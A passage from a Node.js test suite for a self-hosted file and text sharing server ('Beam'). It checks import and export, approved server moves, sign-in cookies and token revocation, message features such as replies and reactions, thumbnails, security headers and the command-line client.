  run = await runNode(['import', file, '--force'], serverEnv(8792, target));
  assert.equal(run.code, 0, run.out);
  assert.ok(fs.readdirSync(path.join(target, 'data')).some(n => n.startsWith('replaced-')), 'the old contents were set aside');
  const t = await startServer('import', 8792, { keep: true });
  try {
    assert.equal(t.key, K);
    const items = (await t.req('GET', '/api/items', { headers: h })).json.items;
    assert.equal(items.length, 3);
    const pic = items.find(i => i.name === 'pic.jpg');
    assert.equal(pic.thumb, true);
    assert.equal((await t.req('GET', `/api/file/${pic.id}`, { headers: h, raw: true })).body.length, 50_000);
    const big = items.find(i => i.truncated);
    assert.equal((await t.req('GET', `/api/items/${big.id}/text`, { headers: h })).body.length, 80_000);
    assert.ok(fs.existsSync(path.join(t.dist, 'Beam.exe')), 'app builds came along');
    // offline export of a stopped server
    await t.stop();
    run = await runNode(['export', path.join(TMP, 'offline.tar.gz')], serverEnv(8792, target));
    assert.equal(run.code, 0, run.out);
    assert.ok(tarNames(fs.readFileSync(path.join(TMP, 'offline.tar.gz'))).includes('items.json'));
  } finally { await t.stop(); }
  // base-256 sizes (files of 8 GiB and more)
  const tar = require(path.join(ROOT, 'lib', 'tar.js'));
  const hdr = tar.header('files/0123456789abcdef', 9 * 1024 ** 3, Date.now());
  const gz = zlib.gzipSync(Buffer.concat([hdr, Buffer.alloc(512)]));
  const { Readable } = require('node:stream');
  const it = tar.entries(Readable.from([gz]))[Symbol.asyncIterator]();
  const first = await it.next();
  assert.equal(first.value.size, 9 * 1024 ** 3);
  await it.return();
});

test('B5: import-from copies a running Beam after approval and moves everyone over', async () => {
  const old = await startServer('if-old', 8796);
  let neu;
  try {
    const K = old.key;
    const h = app(K, 'ifdevice001', 'Desk');
    await sendText(old, h, 'carry me');
    await upload(old, h, 'doc.pdf', crypto.randomBytes(20_000));
    const target = path.join(TMP, 'if-new');
    fs.rmSync(target, { recursive: true, force: true });
    const live = { out: '' };
    const running = runNode(['import-from', `http://127.0.0.1:${old.port}`, '--public-url', 'http://127.0.0.1:8795'], serverEnv(8795, target), { live });
    // (1.23.3, audit 2026-10-11 S-3) A move is announced to no one: it's approved with the code the new server shows.
    const code = await waitFor(() => /Code: (\S+)/.exec(live.out)?.[1], 15000);
    assert.ok(!(await old.req('GET', '/api/login-requests', { headers: h })).json.requests.some(r => r.purpose === 'move'), 'not listed');
    const request = (await old.req('GET', `/api/login-requests?code=${encodeURIComponent(code)}`, { headers: h })).json;
    assert.match(request.name, /Move Beam to/);
    await post(old, '/api/login-requests/approve', { code }, h);
    const result = await running;
    assert.equal(result.code, 0, result.out);
    const frozen = await post(old, '/api/text', { text: 'during the move' }, h);
    assert.equal(frozen.status, 503, 'changes wait while the move is pending');
    neu = await startServer('if-new', 8795, { keep: true });
    await waitFor(async () => (await old.req('GET', '/api/items', { headers: h })).status === 410, 15000);
    const items = (await neu.req('GET', '/api/items', { headers: h })).json.items;
    assert.equal(items.length, 2);
    assert.ok(!fs.readFileSync(path.join(target, 'data', 'tokens.json'), 'utf8').includes('"scope":"move"'), 'the move sign-in is not kept');
    // (1.7.3, S-14) ...and the old server revokes it once the move is done (it could export everything until then)
    await waitFor(() => !fs.readFileSync(path.join(old.data, 'tokens.json'), 'utf8').includes('"scope":"move"'), 10000);
  } finally { await old.stop(); await neu?.stop(); }
});

test('1.7.6/1.7.7/1.11.1: __Host-beam_key signs in before the legacy beam_key, which counts only over plain http; over https sign-ins set the new name, and signing out clears both', async () => {
  const s = await startServer('hostcookie', 8792);
  try {
    const key = (await post(s, '/api/login', { secret: s.key, client: 'app', platform: 'windows' }, { 'X-Beam-Device-Id': 'hostcook001', ...from('100.64.76.1') })).json.key;
    const https = viaServe('100.64.76.1');
    const me = (c, via = from('100.64.76.1')) => s.req('GET', '/api/me', { headers: { Cookie: c, ...via } });
    const setCookies = r => [].concat(r.headers['set-cookie'] || []);
    assert.equal((await me(`__Host-beam_key=${key}`)).status, 200, 'the new name');
    let r = await me(`beam_key=${key}`);
    assert.equal(r.status, 200, 'the old name over plain http (this PC\'s own app)');
    assert.deepEqual(setCookies(r), [], 'plain http keeps the old name');
    assert.equal((await me(`__Host-beam_key=notatoken; beam_key=${key}`)).status, 200, 'a stale new one falls back to the old');
    assert.equal((await me('__Host-beam_key=notatoken')).status, 401);
    // (1.11.1, step 3) over https the old name isn't read: nothing is moved over any more
    r = await me(`beam_key=${key}`, https);
    assert.equal(r.status, 401, 'the old name over https');
    assert.deepEqual(setCookies(r), []);
    assert.equal((await me(`__Host-beam_key=${key}`, https)).status, 200, 'the new one over https');
    await post(s, '/api/password', { password: 'host cookie pass' }, app(s.key, 'hostcook002'));
    r = await post(s, '/api/login', { secret: 'host cookie pass', remember: false }, { ...https, ...sameOrigin, Cookie: 'beam_device_id=hostcook003' });
    assert.equal(r.status, 204);
    assert.match(setCookies(r)[0], /^__Host-beam_key=bt_[^;]+; Path=\/; HttpOnly; SameSite=Lax; Secure$/, 'a session sign-in, under the new name');
    assert.match(setCookies(r)[1], /^beam_key=; Path=\/; Max-Age=0;/);
    const out = await post(s, '/api/logout', {}, { ...https, ...sameOrigin, Cookie: `__Host-beam_key=${key}` });
    assert.equal(out.status, 204);
    const cleared = setCookies(out);
    assert.ok(cleared.some(c => /^beam_key=;.*Max-Age=0/.test(c)) && cleared.some(c => /^__Host-beam_key=; Path=\/; Max-Age=0;.*Secure/.test(c)), cleared.join(' | '));
    assert.equal((await me(`__Host-beam_key=${key}`)).status, 401, 'signed out');
  } finally { await s.stop(); }
});

test('1.7.3: a revoked migration sign-in never comes back; one answer for a move target that isn’t a Beam; a move called off revokes its sign-in; browsers unused for half a year are signed out; BEAM_REQUIRE_DATA won’t start without devices.json', async () => {
  let s = await startServer('audit173', 8791);
  try {
    const K = s.key;
    const admin = { ...app(K, 'admin000001', 'Admin'), ...from('100.64.73.2') };
    // B-15: a master-key client is offered its own sign-in; once revoked, the next offer is a new value. Also when its
    // device was merged into another first (two ids from this machine: the older goes into the newer) and that one
    // is removed.
    for (const [id, merge] of [['migdev00001', null], ['migdev00002', 'migdev00003']]) {
      // (the merge case: two apps of the same Windows account, as a reinstall needs since audit S-2)
      const net = merge ? { 'X-Beam-Profile': 'a1a1a1a1a1a1a1a1' } : from('100.64.73.1');
      let r = await s.req('GET', '/api/me', { headers: { ...app(K, id, 'Mig'), ...net } });
      const t1 = r.headers['x-beam-token'];
      assert.ok(t1?.startsWith('bt_'), `${id}: offered its own sign-in`);
      assert.equal((await s.req('GET', '/api/me', { headers: { ...app(t1, id), ...net } })).status, 200);
      if (merge) assert.equal((await s.req('GET', '/api/me', { headers: { ...app(K, merge, 'Mig 2'), ...net } })).json.you, merge);
      assert.equal((await s.req('DELETE', `/api/devices/${merge || id}`, { headers: admin })).status, 204);
      r = await s.req('GET', '/api/me', { headers: { ...app(K, id, 'Mig'), ...net } });
      assert.ok(r.headers['x-beam-token'] && r.headers['x-beam-token'] !== t1, `${id}: a new value`);
      assert.equal((await s.req('GET', '/api/me', { headers: { ...app(t1, id), ...net } })).status, 401, `${id}: the revoked one stays revoked`);
    }
    let r;
    // S-15: nothing listening and something that isn't Beam get the same answer.
    const other = http.createServer((q, a) => { a.writeHead(200, { 'Content-Type': 'text/plain' }); a.end('hello'); });
    await new Promise(res => other.listen(0, '127.0.0.1', res));
    const closed = http.createServer();
    await new Promise(res => closed.listen(0, '127.0.0.1', res));
    const closedPort = closed.address().port;
    await new Promise(res => closed.close(res));
    try {
      const answers = [];
      for (const to of [`http://127.0.0.1:${other.address().port}`, `http://127.0.0.1:${closedPort}`]) {
        r = await post(s, '/api/move', { to }, admin);
        answers.push([r.status, String(r.json.error).replace(to, '<to>')]);
      }
      assert.deepEqual(answers, [[409, 'No Beam server answered at <to>'], [409, 'No Beam server answered at <to>']]);
    } finally { other.close(); }
    // S-14: a move sign-in (approved like import-from's) is revoked when the move is called off.
    const lr = (await post(s, '/api/login-requests', { name: 'Move Beam', platform: 'server', purpose: 'move' })).json;
    // (audit 2026-10-11 S-3) Listed nowhere (and announced to no one): only its code finds it.
    assert.ok(!(await s.req('GET', '/api/login-requests', { headers: admin })).json.requests.some(x => x.id === lr.id), 'not listed');
    const found = (await s.req('GET', `/api/login-requests?code=${encodeURIComponent(lr.code)}`, { headers: admin })).json;
    assert.deepEqual([found.id, found.purpose], [lr.id, 'move'], 'found by its code');
    await post(s, '/api/login-requests/approve', { code: lr.code }, admin);
    const moveKey = (await s.req('GET', `/api/login-requests/${lr.id}`, { headers: { 'X-Beam-Login-Secret': lr.secret } })).json.key;
    assert.ok(moveKey);
    assert.equal((await s.req('DELETE', '/api/move', { headers: { Authorization: `Bearer ${moveKey}` } })).status, 204);
    assert.equal((await s.req('DELETE', '/api/move', { headers: { Authorization: `Bearer ${moveKey}` } })).status, 401, 'revoked');
    // S-07: the build's signature in Beam.exe.json goes out with the offer; the SHA-256 and size are the server's own.
    const exeBytes = crypto.randomBytes(5000);
    fs.writeFileSync(path.join(s.dist, 'Beam.exe'), exeBytes);
    fs.writeFileSync(path.join(s.dist, 'Beam.exe.json'), JSON.stringify({ version: '9.9.9', sha256: 'stale', size: 1, sig: 'c2lnbmF0dXJl' }));
    const offer = (await s.req('GET', '/api/updates', { headers: admin })).json.windows;
    assert.deepEqual([offer.version, offer.sig, offer.size, offer.sha256], ['9.9.9', 'c2lnbmF0dXJl', 5000, crypto.createHash('sha256').update(exeBytes).digest('hex')]);
    // S-34: a browser's sign-in that went unused for half a year ends; a Beam app's doesn't.
    const browser = cookieValue(await post(s, '/api/login', { secret: K }, { Cookie: 'beam_device_id=oldbrowser1' }));
    const appKey = (await post(s, '/api/login', { secret: K, client: 'app', platform: 'windows' }, { 'X-Beam-Device-Id': 'oldappdev01' })).json.key;
    const tokensFile = path.join(s.data, 'tokens.json');
    const hashOf = t => crypto.createHash('sha256').update(t).digest('hex');
    await waitFor(() => { const f = fs.readFileSync(tokensFile, 'utf8'); return f.includes(hashOf(browser)) && f.includes(hashOf(appKey)); });
    await s.stop();
    const store = JSON.parse(fs.readFileSync(tokensFile, 'utf8'));
    for (const t of [browser, appKey]) Object.assign(store.tokens[hashOf(t)], { created: Date.now() - 200 * 86400e3, lastUsed: Date.now() - 181 * 86400e3 });
    fs.writeFileSync(tokensFile, JSON.stringify(store));
    s = await startServer('audit173', 8791, { keep: true });
    assert.equal((await s.req('GET', '/api/me', { headers: { Cookie: `beam_key=${browser}; beam_device_id=oldbrowser1` } })).status, 401, 'the browser signs in again');
    assert.equal((await s.req('GET', '/api/me', { headers: app(appKey, 'oldappdev01') })).status, 200, 'the app stays signed in');
    // B-09: with BEAM_REQUIRE_DATA=1 an unreadable devices.json (no .tmp or .bak to fall back on) stops the start, also the next one.
    await s.stop();
    for (const f of fs.readdirSync(s.data)) if (f.startsWith('devices.json')) fs.rmSync(path.join(s.data, f));
    fs.writeFileSync(path.join(s.data, 'devices.json'), '[]');
    for (let i = 0; i < 2; i++) {
      s = await startServer('audit173', 8791, { keep: true, expectExit: true, env: { BEAM_REQUIRE_DATA: '1' } });
      assert.equal(await s.exited, 78, s.out);
      assert.match(s.out, /devices\.json .*couldn't be read .*BEAM_REQUIRE_DATA=1/);
    }
    for (const f of fs.readdirSync(s.data)) if (f.startsWith('devices.json.broken-')) fs.rmSync(path.join(s.data, f));
    s = await startServer('audit173', 8791, { keep: true, env: { BEAM_REQUIRE_DATA: '1' } });
  } finally { await s.stop(); }
});

// ---------------------------------------------------------------- B6–B9, C5 items

test('B6–B9: forward, bulk delete, pin, read markers', async () => {
  const s = await startServer('items', 8791);
  try {
    const K = s.key;
    const a = app(K, 'itemsaaa001', 'A');
    const b = app(K, 'itemsbbb001', 'B', 'android');
    await s.req('GET', '/api/me', { headers: b });
    const ev = await openEvents(s.port, b);
    const f = await upload(s, a, 'big.bin', crypto.randomBytes(100_000), { to: ['itemsaaa001'] });
    let r = await post(s, `/api/items/${f.id}/forward`, { to: ['B'] }, a);
    assert.equal(r.status, 201);
    assert.deepEqual(r.json.to, ['itemsbbb001']);
    assert.equal(r.json.forwardedFrom, f.id);
    assert.equal(fs.statSync(path.join(s.data, 'files', r.json.id)).nlink, 2, 'hard-linked, not copied');
    const t = await sendText(s, a, 'forward me');
    r = await post(s, `/api/items/${t.id}/forward`, {}, b);
    assert.equal(r.json.text, 'forward me');
    assert.equal(r.json.from, 'itemsbbb001');
    await s.req('POST', `/api/items/${t.id}/ack`, { headers: b });
    r = await s.req('PATCH', `/api/items/${t.id}`, { headers: json(a), body: JSON.stringify({ pinned: true }) });
    assert.equal(r.json.pinned, true);
    const upd = await ev.wait('update', d => d.id === t.id && d.pinned);
    assert.ok(upd.data.delivered.itemsbbb001, 'pin updates keep the delivered map');
    assert.equal((await s.req('PATCH', `/api/items/${f.id}`, { headers: json(a), body: JSON.stringify({ text: 'x' }) })).status, 400, 'a file has no words to change');
    assert.equal((await s.req('PATCH', `/api/items/${t.id}`, { headers: json(a), body: JSON.stringify({ size: 1 }) })).status, 400);
    r = await post(s, '/api/items/delete', { ids: [f.id, t.id, 'ffffffffffffffff'] }, a);
    assert.equal(r.json.deleted, 2);
    await ev.wait('delete', d => d.id === f.id);
    r = await s.req('PUT', '/api/read', { headers: json(b), body: JSON.stringify({ conversation: 'itemsaaa001', ts: 5000 }) });
    assert.equal(r.json.read.itemsaaa001, 5000);
    await ev.wait('read', d => d.device === 'itemsbbb001' && d.ts === 5000);
    await s.req('PUT', '/api/read', { headers: json(b), body: JSON.stringify({ conversation: 'itemsaaa001', ts: 10 }) });
    assert.equal((await s.req('GET', '/api/me', { headers: b })).json.read.itemsaaa001, 5000, 'markers only move forward');
    assert.equal((await s.req('PUT', '/api/read', { headers: json(b), body: JSON.stringify({ conversation: 'nope', ts: 1 }) })).status, 400);
    ev.close();
  } finally { await s.stop(); }
});

test('1.14.0: a reply keeps what it answers (a preview that stays after edits); reactions are each device’s own; a text can be edited (a long one too); the update events carry them', async () => {
  const s = await startServer('chat114', 8792);
  try {
    const K = s.key;
    const a = app(K, 'chataaaa0001', 'A');
    const b = app(K, 'chatbbbb0001', 'B', 'android');
    await s.req('GET', '/api/me', { headers: b });
    const ev = await openEvents(s.port, b);
    const first = await sendText(s, a, 'Where are the keys?');
    // A reply: the message it answers, with a preview.
    let r = await post(s, '/api/text', { text: 'On the hook', reply: first.id }, b);
    assert.equal(r.status, 201, r.body);
    assert.deepEqual(r.json.reply, { id: first.id, kind: 'text', from: 'chataaaa0001', device: 'A', text: 'Where are the keys?' });
    const answer = r.json;
    r = await post(s, '/api/text', { text: 'To what?', reply: 'ffffffffffffffff' }, b);
    assert.deepEqual(r.json.reply, { id: 'ffffffffffffffff' }, 'one that is gone keeps its id');
    assert.equal((await post(s, '/api/text', { text: 'x', reply: 'nope' }, b)).status, 400);
    // Reactions: each device's own; the last one off leaves none.
    const thumbs = encodeURIComponent('👍');
    r = await s.req('PUT', `/api/items/${first.id}/reactions/${thumbs}`, { headers: b });
    assert.equal(r.status, 200, r.body);
    assert.deepEqual(r.json.reactions, { '👍': ['chatbbbb0001'] });
    await ev.wait('update', d => d.id === first.id && d.reactions?.['👍']?.length === 1);
    r = await s.req('PUT', `/api/items/${first.id}/reactions/${thumbs}`, { headers: a });
    assert.deepEqual(r.json.reactions, { '👍': ['chatbbbb0001', 'chataaaa0001'] });
    r = await s.req('PUT', `/api/items/${first.id}/reactions/${encodeURIComponent('❤️')}`, { headers: a });
    assert.deepEqual(Object.keys(r.json.reactions), ['👍', '❤️']);
    for (const [e, who] of [['👍', b], ['👍', a], ['❤️', a]]) r = await s.req('DELETE', `/api/items/${first.id}/reactions/${encodeURIComponent(e)}`, { headers: who });
    assert.equal(r.json.reactions, undefined, 'none left');
    await ev.wait('update', d => d.id === first.id && d.reactions && !Object.keys(d.reactions).length);
    assert.equal((await s.req('PUT', `/api/items/${first.id}/reactions/${encodeURIComponent('a b')}`, { headers: a })).status, 400);
    assert.equal((await s.req('PUT', `/api/items/ffffffffffffffff/reactions/${thumbs}`, { headers: a })).status, 404);
    // Edits: the new words and `edited`, in the event too; the reply's preview stays as it was.
    r = await s.req('PATCH', `/api/items/${first.id}`, { headers: json(a), body: JSON.stringify({ text: 'Where are the car keys?' }) });
    assert.equal(r.status, 200, r.body);
    assert.equal(r.json.text, 'Where are the car keys?');
    assert.ok(r.json.edited > 0);
    await ev.wait('update', d => d.id === first.id && d.text === 'Where are the car keys?' && d.edited > 0 && d.truncated === false);
    const items = (await s.req('GET', '/api/items', { headers: a })).json.items;
    assert.equal(items.find(i => i.id === answer.id).reply.text, 'Where are the keys?', 'the reply quotes it as it was');
    assert.equal((await s.req('PATCH', `/api/items/${first.id}`, { headers: json(a), body: JSON.stringify({ text: '   ' }) })).status, 400, 'nothing left');
    // A long one goes to data/texts (lists carry a preview), and back inline when it's short again.
    const long = 'k'.repeat(70_000);
    r = await s.req('PATCH', `/api/items/${first.id}`, { headers: json(a), body: JSON.stringify({ text: long }) });
    assert.deepEqual([r.json.truncated, r.json.textLength], [true, 70_000]);
    assert.equal((await s.req('GET', `/api/items/${first.id}/text`, { headers: a })).body, long);
    assert.ok(fs.existsSync(path.join(s.data, 'texts', `${first.id}.txt`)));
    r = await s.req('PATCH', `/api/items/${first.id}`, { headers: json(a), body: JSON.stringify({ text: 'short again' }) });
    assert.deepEqual([r.json.text, r.json.truncated], ['short again', undefined]);
    assert.ok(!fs.existsSync(path.join(s.data, 'texts', `${first.id}.txt`)), 'its long copy is gone');
    ev.close();
  } finally { await s.stop(); }
});

test('C5/C9: thumbnails and upload progress events', async () => {
  const s = await startServer('thumbs', 8791);
  try {
    const K = s.key;
    const a = app(K, 'thumbaaa001', 'A');
    const ev = await openEvents(s.port, app(K, 'thumbbbb001', 'B', 'android'));
    const init = await post(s, '/api/uploads', { name: 'photo.jpg', size: 3_000_000, w: 4000, h: 3000 }, a);
    await ev.wait('upload', d => d.id === init.json.id && d.offset === 0 && d.name === 'photo.jpg');
    const put = await s.req('PUT', `/api/uploads/${init.json.id}?offset=0`, { headers: { ...a, 'Content-Type': 'application/octet-stream' }, body: crypto.randomBytes(3_000_000) });
    assert.equal(put.status, 201);
    await ev.wait('upload-done', d => d.id === init.json.id);
    const item = put.json.item;
    assert.equal(item.w, 4000);
    const jpeg = Buffer.concat([JPEG_HEAD, crypto.randomBytes(1000)]);
    let r = await s.req('PUT', `/api/items/${item.id}/thumb`, { headers: { ...a, 'Content-Type': 'image/jpeg' }, body: jpeg });
    assert.equal(r.status, 204);
    await ev.wait('update', d => d.id === item.id && d.thumb === true && d.delivered);
    r = await s.req('GET', `/api/items/${item.id}/thumb`, { headers: a, raw: true });
    assert.equal(r.headers['content-type'], 'image/jpeg');
    assert.equal(Buffer.compare(r.body, jpeg), 0);
    assert.equal((await s.req('PUT', `/api/items/${item.id}/thumb`, { headers: { ...a, 'Content-Type': 'image/jpeg' }, body: 'not a jpeg' })).status, 400);
    assert.equal((await s.req('PUT', `/api/items/${item.id}/thumb`, { headers: { ...a, 'Content-Type': 'image/png' }, body: jpeg })).status, 415);
    // Too big: a 413, or a reset when the server closes the connection before the rest of the body arrives (closing
    // with unread data resets it; a timing artifact). Either way the stored thumbnail is unchanged.
    r = await s.req('PUT', `/api/items/${item.id}/thumb`, { headers: { ...a, 'Content-Type': 'image/jpeg' }, body: Buffer.alloc(300_000, 0xff) });
    assert.ok([413, 'reset'].includes(r.status), `oversize thumbnail: ${r.status}`);
    assert.equal(Buffer.compare((await s.req('GET', `/api/items/${item.id}/thumb`, { headers: a, raw: true })).body, jpeg), 0, 'the old thumbnail stays');
    const doc = (await s.req('PUT', '/api/file?name=a.pdf', { headers: a, body: 'x' })).json;
    assert.equal((await s.req('PUT', `/api/items/${doc.id}/thumb`, { headers: { ...a, 'Content-Type': 'image/jpeg' }, body: jpeg })).status, 400);
    const fwd = (await post(s, `/api/items/${item.id}/forward`, {}, a)).json;
    assert.equal(fwd.thumb, true);
    await s.req('DELETE', `/api/items/${item.id}`, { headers: a });
    await sleep(200);
    assert.ok(!fs.existsSync(path.join(s.data, 'thumbs', item.id)));
    assert.ok(fs.existsSync(path.join(s.data, 'thumbs', fwd.id)));
    const init2 = await post(s, '/api/uploads', { name: 'x.bin', size: 10 }, a);
    await s.req('DELETE', `/api/uploads/${init2.json.id}`, { headers: a });
    await ev.wait('upload-cancelled', d => d.id === init2.json.id);
    ev.close();
  } finally { await s.stop(); }
});

// ---------------------------------------------------------------- C1–C4 static, logout, me

test('C2–C4: static caching and gzip, security headers, logout clears the site, machine name', async () => {
  const s = await startServer('static', 8791);
  try {
    let r = await s.req('GET', '/', { headers: { 'Accept-Encoding': 'gzip' }, raw: true });
    assert.equal(r.headers['content-encoding'], 'gzip');
    assert.match(zlib.gunzipSync(r.body).toString('utf8'), /<html|<!doctype/i);
    assert.match(r.headers['content-security-policy'], /object-src 'none'.*frame-src 'self'.*worker-src 'self'/);
    assert.equal(r.headers['cross-origin-opener-policy'], 'same-origin');
    assert.equal(r.headers['cache-control'], 'no-cache');
    const again = await s.req('GET', '/', { headers: { 'If-None-Match': r.headers.etag } });
    assert.equal(again.status, 304);
    const K = s.key;
    const login = await post(s, '/api/login', { secret: K }, { ...sameOrigin, Cookie: 'beam_device_id=staticbr001' });
    r = await s.req('POST', '/api/logout', { headers: { ...cookie(cookieValue(login), 'staticbr001'), ...sameOrigin } });
    assert.equal(r.headers['clear-site-data'], '"cache", "storage"');
    assert.equal((await s.req('GET', '/api/me', { headers: cookie(cookieValue(login), 'staticbr001') })).status, 401, 'logout revokes the token');
    r = await s.req('GET', '/api/me', { headers: app(K, 'staticapp01') });
    assert.ok(r.json.machine?.name, 'the server knows its own name');
  } finally { await s.stop(); }
});

// ---------------------------------------------------------------- CLI (A21)
// The CLI runs with a scratch home folder, so it never sees a real ~/.beam.json. Nothing here touches the
// clipboard, notifications or the browser (get/listen use --no-copy/--no-notify; clip and open are not run).

function cli(args, { home, env = {}, timeout = 60000 } = {}) {
  return new Promise(resolve => {
    const child = spawn(process.execPath, [path.join(ROOT, 'cli', 'beam.js'), ...args], {
      env: cleanEnv({ USERPROFILE: home, HOME: home, ...env }), stdio: ['ignore', 'pipe', 'pipe'], windowsHide: true,
    });
    children.add(child);
    let out = '';
    child.stdout.on('data', d => { out += d; });
    child.stderr.on('data', d => { out += d; });
    const timer = setTimeout(() => child.kill(), timeout);
    child.on('exit', code => { clearTimeout(timer); children.delete(child); resolve({ code, out, child }); });
    resolve.child = child;
  });
}

const homeDir = name => {
  const dir = path.join(TMP, `home-${name}`);
  fs.rmSync(dir, { recursive: true, force: true });
  fs.mkdirSync(dir, { recursive: true });
  return dir;
};
const cliConfig = home => JSON.parse(fs.readFileSync(path.join(home, '.beam.json'), 'utf8'));

test('A21 CLI: friendly option errors, stable id for env-only runs, token switch, adopting its id', async () => {
  const s = await startServer('cli1', 8791);
  try {
    const K = s.key;
    const base = `http://127.0.0.1:${s.port}`;
    const home = homeDir('cli1');
    let r = await cli(['--too', 'x'], { home });
    assert.equal(r.code, 2);
    assert.match(r.out, /Unknown option '--too'/);
    assert.doesNotMatch(r.out, /at parseArgs|node:internal/);
    const envOnly = { BEAM_URL: base, BEAM_KEY: K };
    await cli(['devices'], { home: homeDir('cli1-env'), env: envOnly });
    await cli(['devices'], { home: homeDir('cli1-env'), env: envOnly });
    let devs = (await s.req('GET', '/api/devices', { headers: app(K, 'observer001') })).json.devices;
    assert.equal(devs.filter(d => d.platform === 'cli').length, 1, 'one device, not one per run');
    r = await cli(['setup', `${base}/?key=${K}`, '--name', 'Laptop'], { home });
    assert.equal(r.code, 0, r.out);
    await cli(['devices'], { home });
    assert.ok(cliConfig(home).key.startsWith('bt_'), 'switched from the master key to its own token');
    const id = cliConfig(home).deviceId;
    fs.writeFileSync(path.join(home, '.beam.json'), JSON.stringify({ ...cliConfig(home), deviceId: 'somethingelse1' }));
    r = await cli(['devices'], { home });
    assert.equal(cliConfig(home).deviceId, id, 'adopted the id its token belongs to');
    assert.match(r.out, /Laptop .*\(this computer\)/);
    r = await cli(['status'], { home });
    assert.match(r.out, /its own token/);
    assert.match(r.out, /API 3/);
  } finally { await s.stop(); }
});

test('A21 CLI: login by approval and by password, approve, rm, get --no-copy, listen catches up', async () => {
  const s = await startServer('cli2', 8791);
  try {
    const K = s.key;
    const base = `http://127.0.0.1:${s.port}`;
    const admin = app(K, 'cliadmin001', 'Admin');
    const home = homeDir('cli2');
    const pending = cli(['login', base, '--name', 'Work laptop'], { home });
    const request = await waitFor(async () => (await s.req('GET', '/api/login-requests', { headers: admin })).json.requests.find(q => q.name === 'Work laptop'), 15000);
    assert.equal(request.platform, 'cli');
    assert.ok(request.deviceId);
    await post(s, '/api/login-requests/approve', { code: request.code }, admin);
    let r = await pending;
    assert.equal(r.code, 0, r.out);
    assert.match(r.out, /Signed in to .* as "Work laptop" \(approved by Admin\)/);
    assert.ok(cliConfig(home).key.startsWith('bt_'));
    // approve someone else from the command line
    const lr = (await post(s, '/api/login-requests', { name: 'Tablet' }, from('100.64.9.1'))).json;
    r = await cli(['approve', lr.code, '--yes'], { home });
    assert.equal(r.code, 0, r.out);
    assert.equal((await s.req('GET', `/api/login-requests/${lr.id}`, { headers: { 'X-Beam-Login-Secret': lr.secret } })).json.status, 'approved');
    // password sign-in
    await post(s, '/api/password', { password: 'cli password' }, admin);
    const home2 = homeDir('cli2b');
    r = await cli(['login', base, '--password'], { home: home2, env: { BEAM_PASSWORD: 'cli password' } });
    assert.equal(r.code, 0, r.out);
    // get (without the clipboard) acknowledges; rm by id prefix
    const me = cliConfig(home).deviceId;
    const t = await sendText(s, admin, 'for the laptop', [me]);
    r = await cli(['get', '--no-copy'], { home });
    assert.match(r.out, /for the laptop/);
    assert.ok((await s.req('GET', `/api/items/${t.id}`, { headers: admin })).json.delivered[me], 'beam get acknowledges');
    r = await cli(['ls'], { home });
    assert.ok(r.out.includes(t.id.slice(0, 8)));
    r = await cli(['rm', t.id.slice(0, 6)], { home });
    assert.equal(r.code, 0, r.out);
    assert.equal((await s.req('GET', `/api/items/${t.id}`, { headers: admin })).status, 404);
    // listen picks up what arrived while it wasn't running
    const missed = await sendText(s, admin, 'sent while you were away', [me]);
    const listening = cli(['listen', '--no-copy', '--no-notify', '--no-save'], { home, timeout: 8000 });
    await waitFor(async () => (await s.req('GET', `/api/items/${missed.id}`, { headers: admin })).json.delivered[me], 7000);
    r = await listening;
    assert.match(r.out, /sent while you were away/);
  } finally { await s.stop(); }
});

test('1.4.1 CLI (audit 2026-10-11): a typo isn’t sent as a file; get and pull by id; --json; logout', async () => {
  const s = await startServer('cli141', 8791);
  try {
    const K = s.key;
    const base = `http://127.0.0.1:${s.port}`;
    const admin = app(K, 'cliadmin141', 'Admin');
    const home = homeDir('cli141');
    let r = await cli(['setup', `${base}/?key=${K}`, '--name', 'Pi'], { home });
    assert.equal(r.code, 0, r.out);
    await cli(['devices'], { home }); // (it takes its own token)
    r = await cli(['stauts'], { home });
    assert.equal(r.code, 2);
    assert.match(r.out, /"stauts" isn't a command, or a file here\. Did you mean {2}beam status\?/);
    const me = cliConfig(home).deviceId;
    const first = await sendText(s, admin, 'the first text', [me]);
    await sendText(s, admin, 'the second text', [me]);
    r = await cli(['get', first.id.slice(0, 6), '--no-copy'], { home });
    assert.equal(r.code, 0, r.out);
    assert.match(r.out, /the first text/);
    assert.doesNotMatch(r.out, /the second text/);
    const one = await upload(s, admin, 'one.txt', Buffer.from('one'), { to: [me] });
    await upload(s, admin, 'two.txt', Buffer.from('two'), { to: [me] });
    const into = path.join(home, 'pulled');
    r = await cli(['pull', one.id.slice(0, 6), into], { home });
    assert.equal(r.code, 0, r.out);
    assert.equal(fs.readFileSync(path.join(into, 'one.txt'), 'utf8'), 'one');
    r = await cli(['ls', '--json'], { home });
    const listed = JSON.parse(r.out);
    assert.ok(listed.some(i => i.id === first.id && i.text === 'the first text') && listed.some(i => i.id === one.id && i.name === 'one.txt'), r.out);
    r = await cli(['devices', '--json'], { home });
    assert.ok(JSON.parse(r.out).some(d => d.id === me && d.thisComputer), r.out);
    r = await cli(['status', '--json'], { home });
    assert.equal(JSON.parse(r.out).signedInWith, 'token', r.out);
    const token = cliConfig(home).key;
    r = await cli(['logout'], { home });
    assert.equal(r.code, 0, r.out);
    assert.match(r.out, /Signed out/);
    assert.ok(!cliConfig(home).key && cliConfig(home).deviceId === me, 'the sign-in gone; the address and the id kept');
    assert.equal((await s.req('GET', '/api/me', { headers: app(token, me, 'Pi', 'cli') })).status, 401, 'the server forgot it');
  } finally { await s.stop(); }
});

// (1.5.0) The entries of a .zip, read the plain way (its central directory; each one's data inflated and its CRC checked).
function readZip(buf) {
  const end = buf.lastIndexOf(Buffer.from([0x50, 0x4b, 0x05, 0x06]));
  assert.ok(end >= 0, 'an end of central directory');
  let at = buf.readUInt32LE(end + 16);
  const out = [];
  for (let i = 0; i < buf.readUInt16LE(end + 10); i++) {
    assert.equal(buf.readUInt32LE(at), 0x02014b50, 'a central directory entry');
    const method = buf.readUInt16LE(at + 10), crc = buf.readUInt32LE(at + 16), packed = buf.readUInt32LE(at + 20), size = buf.readUInt32LE(at + 24);
    const nameLen = buf.readUInt16LE(at + 28), extraLen = buf.readUInt16LE(at + 30), commentLen = buf.readUInt16LE(at + 32), local = buf.readUInt32LE(at + 42);
    const name = buf.toString('utf8', at + 46, at + 46 + nameLen);
    assert.equal(buf.readUInt32LE(local), 0x04034b50, `${name}: its local header`);
    assert.equal(buf.readUInt32LE(local + 14), crc, `${name}: the same CRC in its local header`);
    const start = local + 30 + buf.readUInt16LE(local + 26) + buf.readUInt16LE(local + 28);
    const raw = buf.subarray(start, start + packed);
